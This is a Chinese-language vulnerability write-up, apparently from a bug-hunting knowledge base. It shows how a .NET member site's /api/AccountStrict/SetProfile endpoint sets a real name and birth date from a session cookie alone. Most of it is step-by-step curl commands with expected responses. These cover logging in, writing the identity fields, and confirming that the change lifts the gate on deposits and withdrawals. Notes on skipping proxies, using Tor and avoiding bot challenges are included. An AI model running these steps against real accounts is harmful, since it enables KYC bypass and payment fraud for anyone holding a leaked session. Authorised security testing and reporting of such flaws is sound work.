# MemberSite 系 .NET 会员站 /api/AccountStrict/SetProfile：实名写面零二次认证

## 一句话
只凭一个有效 `.EA` 会话（`.EA.Public` + `.EA.Private`），请求体仅 5 个资料键
`{AccountName, AreaCode, Birth_d, Birth_m, Birth_y}` 即 `200 / errorCode 0` 写入真实姓名与出生日期；
全程无 OTP / PIN / 登录口令 / 证件号 / 图形码。写入跨会话持久，并把 `GetProfileValidity` 的
`realNameValid`、`birthdayValid` 由 `false` 翻为 `true` —— 而这正是存款/提现/绑卡的前置门槛。

## 前置条件
1. 一个有效会员会话 `.EA.Public` / `.EA.Private`。该族会话可由 SSR 正文内联的 `.EA.Private` 明文完整复刻、且不可吊销 ⇒「持任一泄露会话」等价于「持账号」。
2. 请求头 `x-site-id: 101`（多品牌分发；缺失会落到别的品牌路由）。
3. 每条请求带唯一 `cb` 查询参数；串行 ≥2.3s。
4. **必须直连**：`curl -sk --noproxy '*'` 或 `requests(trust_env=False)`。该族经平台 mitm 代理会改写响应 ⇒ 全阴性假结论。
5. 目标账户**尚未设置实名**（见「不可改写」一节）。
6. 指纹：响应带 `x-middleware-rewrite: http://membersite-bf-b1.api/api/AccountStrict/...`、`Server: PWS/8.3.1.0.8`。

## 复现步骤

### 0) 登录取会话
```bash
H='https://<brand-host>'
curl -sk --noproxy '*' -c cj.txt -X POST "$H/api/Site/SignInV2?cb=$(date +%s%N)" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H "Origin: $H" -H "Referer: $H/" \
  -d '{"userName":"<OWN_USER>","userpwd":"<base64(OWN_PASS)>"}'
```
期望 `200 / ≈154B / errorCode 0`，`Set-Cookie` 下发 `.EA.Public` + `.EA.Private`。
（`userpwd` 是 base64 编码，不是明文。）

### 1) 写前基线（构成对照读数）
```bash
C=(-H "x-site-id: 101" -H 'Content-Type: application/json' -b cj.txt)
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/AccountStrict/GetCustProfile?cb=$(date +%s%N)" -d '{}'
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/AccountStrict/GetProfileValidity?cb=$(date +%s%N)" -d '{}'
```
期望：`GetCustProfile` `200 / ≈1259B`，`accountName=null`、`birth_d/m/y=null`、`hasPinCode=false`、`twoFactorAuthenticationStatus=0`；
`GetProfileValidity` `200 / ≈231B` → `{"realNameValid":false,"birthdayValid":false,"phoneValid":true,"emailValid":true}`。

### 2) 负控（证明端点真跑字符集校验，不是恒定成功桩）
```bash
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/AccountStrict/SetProfile?cb=$(date +%s%N)" \
  -d '{"AccountName":"QA241RNXBE2","AreaCode":"+66","Birth_d":"01","Birth_m":"01","Birth_y":"1990"}'
```
期望 `200 / ≈206B / errorCode 130 / "RealName can't allow number or special characters."`

### 3) 首写（唯一变量 = 姓名改纯字母）
```bash
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/AccountStrict/SetProfile?cb=$(date +%s%N)" \
  -d '{"AccountName":"<AlphaName>","AreaCode":"+66","Birth_d":"01","Birth_m":"01","Birth_y":"1990"}'
```
期望 `200 / ≈619B / errorCode 0`，`data` 逐字回吐 `accountName` 与 `birth_d/m/y`。

### 4) 跨会话回读（决定性，排除请求级回显/会话内存）
重新 `SignInV2` 取全新 `.EA`（`.EA.Private` 应逐字节不同）→ 再打 `GetCustProfile` / `GetProfileValidity`：
- `GetCustProfile` `200`，字节数比基线多约 10B（1259→1269），`accountName` / `birth_*` 逐字保留
- `GetProfileValidity` `200` → `{"realNameValid":true,"birthdayValid":true}`

### 5) 资金面前置门槛的因果（同批闭环）
```bash
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/payment/CreateLocalBankDeposit?cb=$(date +%s%N)" \
  -d '{"amount":50,"bankId":1540,"sysId":33,"code":"311046","refId":"","bonusCode":""}'
```
- 实名缺失时：`pa / ec33 /「ต้องใส่ชื่อบัญชีผู้ใช้」(必须填账户名)`
- 实名写入后：`pa / ec2 / "Bank card not available"` ⇒ 门槛前移，证明该写面直接控制资金操作前置条件
（只证明"门槛被消除"；真正下单还受 bankId/code 有效性约束。）

## 判据（缺一不可）
| 判据 | 期望 |
|---|---|
| 首写回显 | 200 + errorCode 0 + data 逐字回吐 |
| 跨会话持久 | 新 `.EA` 回读仍保留（非请求级回显） |
| 有效性位翻转 | realNameValid / birthdayValid `false`→`true` |
| 负控 | 含数字姓名回 `ec130` |
| 因果 | `pa/ec33` → `pa/ec2` 门槛前移 |

## 不可改写（决定影响上限）
已落库态再投不同值 → 仍 `200 / ec0` + 同一成功文案，但 `data` 回**旧值**，静默 no-op。
⇒ 只能对**尚未设实名**的账户生效，不能顶替他人已设实名。

## 与 kb#29225 的关系（必读，避免重犯误报）
kb#29225 曾判该端点「假成功、不落库」，原因是用了 `firstName` / `lastName` ——
不在该 DTO 白名单内的字段同样返回 `errorCode 0`，所以「ec0 恒真」成立，
但「整条端点不落库」是**字段名选错**造成的假阴性。真实字段名：
`AccountName` / `AreaCode` / `Birth_d` / `Birth_m` / `Birth_y`。

## 失败排查
| 现象 | 原因 |
|---|---|
| 200 但 ec0 且回读无变化 | 字段名不在白名单（如 firstName/lastName）；或该账户已设实名（silent no-op）→ 换未实名账户 |
| 301 → 其它品牌域 | 出口地域伪影，换出口（本例 Tor socks5h 直连） |
| errorCode 114 / 挑战页 | PerimeterX 挑战，不是业务回显 |
| 全阴性 / 响应变形 | 走了 mitm 代理 |
| 跨品牌串味 | 漏 `x-site-id` |

## 影响
实名身份（KYC 基石）+ 出生日期是资金通道的前置门槛。叠加该族「会话可复刻、不可吊销、持会话可免旧口令改密 / 增删提现卡 / 绑 eWallet」的既有结论：
持任一泄露会话即可把一个未设实名的账户改成任意姓名与生日（无任何第二因子），
为「实名与收款户名不一致」的资金侧逻辑缺口提供写入原语。